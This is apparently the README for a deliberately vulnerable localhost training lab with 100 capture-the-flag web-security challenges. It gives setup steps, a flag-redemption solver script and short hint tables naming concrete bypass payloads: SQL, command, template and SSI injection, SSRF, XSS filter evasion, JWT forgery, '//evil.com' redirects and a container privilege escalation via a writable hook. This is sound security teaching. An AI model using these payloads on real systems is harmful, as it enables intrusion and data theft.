# NULL//VOID — NIGHTMARE Mode Guide

> A deliberately-vulnerable training lab. **Localhost practice only.** Never expose it to a
> network you don't control. Reading the source is not "solving" — the point is to *exploit*.

NIGHTMARE is the only mode. It now ships **100 flags**. Flags **#2** and **#3** stay as gentle
warm-ups (~5–10%). **Every other flag (98 of them) is a multi-step chain (~85–90%)**: you exploit
a *hardened* bug to pull a **shard**, grind a small **proof-of-work**, redeem it at the **vault**,
and locally **decode** the sealed flag. An AI can hand you one command; it can't hand you the
whole chain. That's the idea.

The original 32 (#1–#36) live in `nightmare.js`; the **68-flag expansion (#37–#104)** lives in
`flags-100.js` + `nm-expansion.js` and covers the full pentester curriculum: deep injection,
auth/JWT/OAuth/SAML, access-control & API logic, client-side, crypto, SSRF/cloud/container, and
simulated cross-domain challenges (stego, reversing, Kerberoasting, buffer-overflow, mobile). The
vault is generic — **the same five-step protocol below works for every id 5–104.**

---

## 1. Run it

**Node (host):**
```bash
npm install
HARD_MODE=true node server.js      # http://127.0.0.1:8080
```

**Docker (needed for #25, the container privesc):**
```bash
docker build -t nullvoid-lab .
docker run -d --name nv -p 127.0.0.1:8080:8080 nullvoid-lab
```

Set `export T=http://127.0.0.1:8080` and you're ready.

---

## 2. The universal NIGHTMARE protocol

Every hard flag follows the **same five steps**:

1. **RECON** — ask the vault what the flag needs. The brief is base64:
   ```bash
   curl -s "$T/vault?id=11" | python3 -c "import sys,json,base64;print(base64.b64decode(json.load(sys.stdin)['brief_b64']).decode())"
   ```
2. **EXPLOIT** — abuse the hardened bug the brief points at. You get a **24-hex shard**, *not* the flag.
3. **PROOF-OF-WORK** — brute a `proof` so `sha256("<shard>:<proof>")` starts with `0000`.
4. **REDEEM** — `POST /vault {id, shard, proof}` → a **sealed** (XOR-encrypted) flag, base64.
5. **DECODE** — `flag = XOR( base64decode(sealed_b64), sha256(shard_ascii) )`.

The redeem reply also carries a `poem`: four rhyming lines on what the bug teaches, and `next`: one line pointing at your next unsolved flag.

The real `NEON{...}` never appears in any HTTP response — only its XOR-sealed form does.

### Reusable solver — `nmsolve.py`
Save this once; it does steps 3–5 for you so you can focus on the *exploit*:
```python
#!/usr/bin/env python3
# usage: python3 nmsolve.py <id> <shard>   (reads T env or defaults to localhost:8080)
import sys, os, json, base64, hashlib, urllib.request
T = os.environ.get("T", "http://127.0.0.1:8080")
fid, shard = sys.argv[1], sys.argv[2]
proof = 0
while not hashlib.sha256(f"{shard}:{proof}".encode()).hexdigest().startswith("0000"):
    proof += 1
req = urllib.request.Request(f"{T}/vault", method="POST",
    data=json.dumps({"id": int(fid), "shard": shard, "proof": str(proof)}).encode(),
    headers={"content-type": "application/json"})
reply = json.loads(urllib.request.urlopen(req).read())
sealed = reply["sealed_b64"]
key = hashlib.sha256(shard.encode()).digest()
b = base64.b64decode(sealed)
flag = "".join(chr(c ^ key[i % len(key)]) for i, c in enumerate(b))
# poem, flag and next-flag line, all in red
print("\033[1;31m" + "\n".join([reply.get("voila", ""), ""] + (reply.get("poem") or []) + ["", flag, "", reply.get("next", "")]) + "\033[0m")
```
So the pattern for any flag becomes: **exploit → copy the shard → `python3 nmsolve.py <id> <shard>`**.

---

## 3. Difficulty ladder & recon briefs

`#1,#4,#8,#10` are retired in NIGHTMARE (folded into the harder versions below).

| # | Name | Class | Diff | Entry hint (full brief: `GET /vault?id=N`) |
|---|------|-------|------|--------------------------------------------|
| 2 | The door was never locked | Default creds | 🟢 easy | Try obvious credentials on `/login`. One request. |
| 3 | ' OR the system breaks | SQLi login | 🟢 easy | Classic auth bypass in the `/login` form. One request. |
| 11 | Fuzz the hidden API | Forced browsing | 🔴 | A debug API wants a specific token header. |
| 12 | Blind, but not safe | Blind SQLi | 🔴 | `/api/lookup` blocks spaces + `select/union/or`; `/**/` and case bypass it. Extract `svc.metrics`' note. |
| 13 | Shell in the machine | OS cmd injection | 🔴 | `/tools/net?host=` strips `;` `|` backtick — but **not** `&`. Windows `echo %NM13%`. |
| 14 | Ask the server to fetch | SSRF | 🔴 | `/api/import?url=` only allows port 9099 and blocks `127.0.0.1`/`localhost`. Use `http://[::1]:9099/shard`. |
| 15 | Sign up as root | Mass assignment | 🔴 | `/register` ignores top-level `role` but trusts a **nested** `attributes.role`. |
| 16 | Crack the signing key | JWT crack | 🔴 | Crack the weak HS256 secret, forge an admin token **for a non-admin id**, hit `/admin`. |
| 17 | Slip past the filter | XSS filter bypass | 🔴 | `/api/reflect?q=` strips `<script>`, `on\w+=`, `<svg`. A space in `onerror =` survives. |
| 18 | Upload something nasty | File upload | 🔴 | `/upload` blocks `.svg/.htm*/.xml` + `<script`. Double-extension + `<svg onload=>`. |
| 5 | Graffiti on the wall | Stored XSS | 🔴 | Comment sanitizer vs a stricter scanner — get a payload past one but not the other. |
| 6 | Someone else's diary | IDOR | 🔴 | `/api/operative?ref=base64(id)` — no ownership check. Admin is id 1. |
| 7 | Down the rabbit hole | Path traversal | 🔴 | `/download?file=` strips `../` once → defeat with `....//`. Target `nm_shard7.txt`. |
| 9 | Who goes there? | Enum + spray | 🔴 | `/api/auth` reveals which users exist. Find the staff handle, spray the blog-hinted password. |
| 19 | The form nobody signed | CSRF | 🔴 | `/account/email` skips the csrf check for `Content-Type: text/plain` simple requests. |
| 20 | Follow me anywhere | Open redirect | 🔴 | `/go?url=` blocks `http(s)://` but not protocol-relative `//evil.com`. |
| 21 | The template ate my input | SSTI → RCE | 🔴 | `/preview` EJS; literal `child_process` filtered → split the string to reach `require`. Read `nm_shard21.txt`. |
| 22 | Entities of mass destruction | XXE | 🔴 | `/xml` blocks `SYSTEM "` (one space). Use two spaces. Read `nm_shard22.txt`. |
| 23 | Any origin welcome | CORS | 🔴 | `/api/userinfo` origin check is an unanchored substring → `https://nullvoid.local.evil.com`. |
| 24 | Polluted to the top | Prototype pollution | 🔴 | `/prefs` filters `__proto__` → use `constructor.prototype`. |
| 26 | Include me out | LFI | 🔴 | `/view?page=` strips `../` once → `....//nm_shard26.txt`. |
| 27 | Guess my reset link | Weak reset | 🔴 | `/reset` token = `sha1(username)[:10]`. Forge it for `admin`. |
| 28 | Twice in a row | Race (TOCTOU) | 🔴 | `/redeem` has a check-then-act window. Fire many requests at once. |
| 29 | Negative shopping | Business logic | 🔴 | `/shop` stacks `SAVE10` coupons with no cap → drive the total negative. |
| 30 | Ask the schema nicely | GraphQL | 🔴 | `/graphql` introspection is on → find the hidden `vaultShard` field + its arg. |
| 31 | Death by iframe | Clickjacking | 🔴 | `/labs/secret` has no frame protection — prove a cross-site frame load with `Sec-Fetch-*`. |
| 32 | Steal the keys to the cloud | SSRF→IMDS | 🔴 | `/cloud?url=` blocks 127.0.0.1/localhost/169.254 → reach the metadata svc at `http://[::1]:1339/`. |
| 33 | Two requests, one socket | Smuggling CL.TE | 🔴 | `/smuggle` desyncs with both `Transfer-Encoding: chunked` + `Content-Length` and a smuggled `GET /admin/shard`. |
| 34 | Poison the well | Cache poisoning | 🔴 | `/cached` reflects `X-Forwarded-Host` but keys the cache without it. |
| 35 | Objects that bite back | Deserialization RCE | 🔴 | `/session/restore` runs `_$$ND_FUNC$$_…()` on parse. Return `process.env.NM35`. |
| 36 | The signature that wasn't | JWT alg:none | 🔴 | `/api/whoami` trusts a Bearer JWT with header `alg:none` and `role:admin`. |
| 25 | Root on the box | Container privesc | 🔴 | From an nvapp shell: `sudo -l` → a root script that **sources** `/opt/nv/hooks/*.sh` (nvapp-writable). Drop a hook that reads `/root/shard25.txt`. |

> Each 🔴 flag only *starts* here. You still have to do PoW + vault + decode (use `nmsolve.py`).

---

## 3b. The 68-flag expansion (#37–#104)

Same protocol (exploit → shard → `nmsolve.py <id> <shard>`). Full brief for any flag is always
`GET /vault?id=N`. Entry hints below.

**Injection deep (#37–46)**

| # | Class | Entry hint |
|---|-------|-----------|
| 37 | Second-order SQLi | Store a payload via `POST /api/nick`; it detonates later in `GET /api/activity`. |
| 38 | UNION SQLi | `GET /api/directory?u=` — `' UNION SELECT` the shard from `nm_vault`. |
| 39 | Error-based SQLi | `GET /api/order?id=` — `extractvalue(1,concat(0x7e,(SELECT …)))` leaks in the error. |
| 40 | Time-based blind SQLi | `GET /api/report?cond=` — true conditions sleep ~80ms; body leaks nothing. |
| 41 | NoSQL injection | `POST /api/nosql/login` — `{"user":"svc.metrics","pass":{"$ne":"x"}}`. |
| 42 | LDAP injection | `GET /api/ldap?user=*&pass=*` — wildcards match the admin filter. |
| 43 | XPath injection | `GET /api/xpath?user=x' or '1'='1&pass=` — tautology. |
| 44 | CRLF injection | `GET /api/track?ref=` — inject `\r\n` + a header line. |
| 45 | SSI injection | `POST /api/render tpl=` — `<!--#exec cmd="id" -->`. |
| 46 | CSV formula injection | `GET /api/export?name=` — a cell starting with `=+-@`. |

**Auth / session / JWT / OAuth / SAML (#47–56)**

| # | Class | Entry hint |
|---|-------|-----------|
| 47 | JWT kid path-traversal | `kid=../nm_pubkey.pem`, HS256-sign with that file's bytes. |
| 48 | JWT jku SSRF | Point `jku` at an attacker JWKS you echo back; HS-verify with its key. |
| 49 | JWT alg confusion (RS256→HS256) | HS256-sign using the RSA **public** PEM as the HMAC secret. |
| 50 | OAuth redirect_uri | Unanchored `^https://app.nullvoid.local` prefix → steal the code. |
| 51 | OAuth state (CSRF) | `/oauth/callback` accepts a code with no `state`. |
| 52 | SAML signature strip | `POST /api/saml/acs` — role=admin assertion with no `<Signature>`. |
| 53 | Session fixation | `GET /api/sess/login?sid=&user=` keeps the attacker-set sid. |
| 54 | Reset host-poisoning | `POST /api/reset/request` builds the link from `X-Forwarded-Host`. |
| 55 | 2FA bypass | `POST /api/2fa/send` leaks the OTP in `X-Debug-OTP`. |
| 56 | Predictable remember-me | token = `sha1('remember:'+user)[:16]`. |

**Access control / API / business logic (#57–66)**

| # | Class | Entry hint |
|---|-------|-----------|
| 57 | BOLA | `GET /api/v3/docs/1?token=` — any token, no ownership check. |
| 58 | Broken function-level auth | `GET /api/v3/admin/export` trusts a client `X-Role: admin`. |
| 59 | HTTP parameter pollution | `?role=user&role=admin` — validates first, applies last. |
| 60 | Excessive data exposure | `GET /api/v3/profile?user=svc.reporting` returns the apiKey. |
| 61 | HTTP method override | `POST /api/item/1` + `X-HTTP-Method-Override: DELETE`. |
| 62 | GraphQL batching | Pack 5+ aliased `login()` calls into one `/graphql2` query. |
| 63 | Rate-limit XFF bypass | Rotate `X-Forwarded-For` on each `/api/login3` attempt. |
| 64 | Workflow bypass | `POST /api/checkout/complete` skips the pay step. |
| 65 | Integer overflow | `/api/coupon/value?amount=4294967297` — `amount|0` truncates past the check. |
| 66 | Replay | `/api/pay/ticket` then confirm the same nonce twice. |

**Client-side (#67–76)** — detectors confirm the executing vector

| # | Class | Entry hint |
|---|-------|-----------|
| 67 | DOM XSS (hash sink) | `/dom` writes `location.hash` → innerHTML; confirm at `/api/dom/scan?frag=`. |
| 68 | Mutation XSS | `/api/sanitize html=</noscript><img src=x onerror=1>`. |
| 69 | CSP bypass (JSONP) | `<script src="/api/jsonp?callback=alert">` gadget. |
| 70 | postMessage origin | `/api/pm/send` from a cross-site origin (no origin check). |
| 71 | CSWSH | `/api/ws/connect?origin=` cross-site; socket trusts the cookie. |
| 72 | DOM clobbering | Clobber `window.config/defaultUrl` with a named element. |
| 73 | Reverse tabnabbing | `target=_blank` link without `rel=noopener`. |
| 74 | Dangling markup | Unterminated `<img src='//attacker/?`. |
| 75 | Client proto pollution | `/api/cpp config={"__proto__":{"srcdoc":"…"}}`. |
| 76 | Client-side redirect | `/api/clientredir?next=//evil` or `javascript:`. |

**Crypto (#77–86)** — real attacks, not gates

| # | Class | Entry hint |
|---|-------|-----------|
| 77 | ECB byte-at-a-time | `/api/ecb?data=` encrypts `data‖SECRET`; recover SECRET block-aligned. |
| 78 | CBC padding oracle | `/api/po` leaks padding ok/bad → decrypt `/api/po/target`. |
| 79 | CBC bit-flipping | Flip token offset 23 (XOR 1) to turn `admin=0`→`admin=1`. |
| 80 | Hash length extension | Build `orig‖0x80‖pad‖bitlen‖admin=true` for `/api/hle`. |
| 81 | Predictable PRNG | LCG (a=1103515245,c=12345,m=2³¹); predict next from `/api/prng/next`. |
| 82 | Timing side-channel | `/api/timing/check` leaks matched-prefix length in `X-Compare-Ns`. |
| 83 | Unsalted MD5 | Crack the hash from `/api/hash/dump` with a wordlist. |
| 84 | Keystream reuse | `/api/otp/pair` reuses the keystream; `p2 = c2 ⊕ (c1 ⊕ p1)`. |
| 85 | Signature stripping | `POST /api/signed data=role=admin` with an **empty** sig. |
| 86 | Textbook RSA malleability | Blind the forbidden message, sign, divide by `r`. |

**SSRF / infra / cloud / container (#87–96)**

| # | Class | Entry hint |
|---|-------|-----------|
| 87 | DNS rebinding | `/api/fetch2?url=http://safe.nullvoid.local/&resolve=127.0.0.1`. |
| 88 | SSRF via redirect | `/api/fetch3` → open redirect on the allowed host → internal. |
| 89 | Gopher smuggling | `/api/fetch4?url=gopher://127.0.0.1:6379/_`. |
| 90 | Spring actuator | `GET /actuator/env` dumps `NULLVOID_SHARD`. |
| 91 | Exposed .git | `GET /.git/config` leaks a deploy-token shard. |
| 92 | Source map leak | `GET /static/app.js.map` → `sourcesContent` API_KEY. |
| 93 | Zip slip | `POST /api/unzip {entries:["../../…"]}`. |
| 94 | Path normalization | `GET /api/file?name=....//....//secret.txt`. |
| 95 | Docker socket | `GET /api/docker?path=/containers/json`. |
| 96 | IMDSv2 | PUT token → GET role creds with it; shard is the SecretAccessKey. |

**Host/cache/DoS + simulated cross-domain (#97–104)**

| # | Class | Entry hint |
|---|-------|-----------|
| 97 | Host header injection | `GET /api/host-echo` + `X-Forwarded-Host: evil.attacker.com`. |
| 98 | Web cache deception | `GET /account/x.css` returns private data, cacheable. |
| 99 | ReDoS | `/api/redos?q=` + long `a…` run then a non-`a` (payload recognised). |
| 100 | Steganography (sim) | `/api/stego` LSB array, MSB-first, 8 bits/char → submit. |
| 101 | Reversing (sim) | `/api/license/seed` gives seed+algo; compute the key. |
| 102 | Kerberoasting (sim) | Crack `/api/kerb/tgs` password with a wordlist, decrypt, read shard. |
| 103 | Buffer overflow (sim) | `POST /api/bof {input}` — overwrite the saved return with `0xdeadc0de`. |
| 104 | Mobile hardcoded secret (sim) | `GET /api/mobile/strings` → `API_SECRET=`. |

> The simulated flags (#99–104) teach domains a web app can't host authentically (DoS, stego,
> reversing, AD/Kerberos, binary exploitation, mobile). They still require the real technique —
> extract the LSB message, run the keygen, crack the ticket, build the overflow — not a guess.

---

## 4. Worked example (#11, the easiest hard flag)

```bash
# 2) exploit -> shard
SHARD=$(curl -s "$T/api/v2/debug" -H "X-Debug-Token: nightmare" | python3 -c "import sys,json;print(json.load(sys.stdin)['shard11'])")
# 3-5) proof-of-work + redeem + decode
python3 nmsolve.py 11 "$SHARD"
#   -> NEON{fuzz_th3_h1dd3n_4p1}
```

For **#25** you run `nmsolve.py` (or an inline Node equivalent) *inside the container* after
`sudo /usr/local/bin/backup.sh` prints the shard, since the vault lives at `127.0.0.1:8080` in the box.

---

## 5. Undo / restore (back to the pre-NIGHTMARE lab)

A full backup of the previous one-step lab was taken before hardening:

```
backup/lab-pre-nightmare-2026-12-10/
```

To revert everything (PowerShell, from the project root):
```powershell
Copy-Item -Recurse -Force "backup/lab-pre-nightmare-2026-12-10/*" "."
```
Then restart the server. That restores `server.js`, the old `hard.js`/`extra.js` wiring,
`Dockerfile`, views and pages exactly as they were. (`nightmare.js`, this guide, and the
`nm_shard*.txt` helper files are extra and harmless to leave behind.)

---

## 6. Notes for authors

- Flag **values never changed** — only the path to each one did.
- Shard secrecy uses `NM_SECRET` (hard-coded default). For a shared/public run, set a random
  `NM_SECRET` env var so shards can't be precomputed from source — then rebuild the Docker image
  (the `/root/shard25.txt` is baked at build with that secret).
- The engine lives in `nightmare.js` and mounts **before** the base routes so it overrides them.
- The **100-flag expansion** is `flags-100.js` (defs #37–#104) + `nm-expansion.js` (routes +
  briefs), mounted right after `nightmare.js` via `mountExpansion(app, nmCtx)` in `server.js`.
  Both share the one generic `/vault` in `nightmare.js`, so a new flag needs only: a def in
  `flags-100.js`, a `BRIEFS` entry, and an exploit route returning `shardFor(id)`.
- The expansion is **purely additive** — the undo backup above still restores the lab to its
  pre-NIGHTMARE state; deleting `flags-100.js` + `nm-expansion.js` (and their two `require`s in
  `server.js`) drops you back to the pre-expansion lab (the core flags #1–#36).
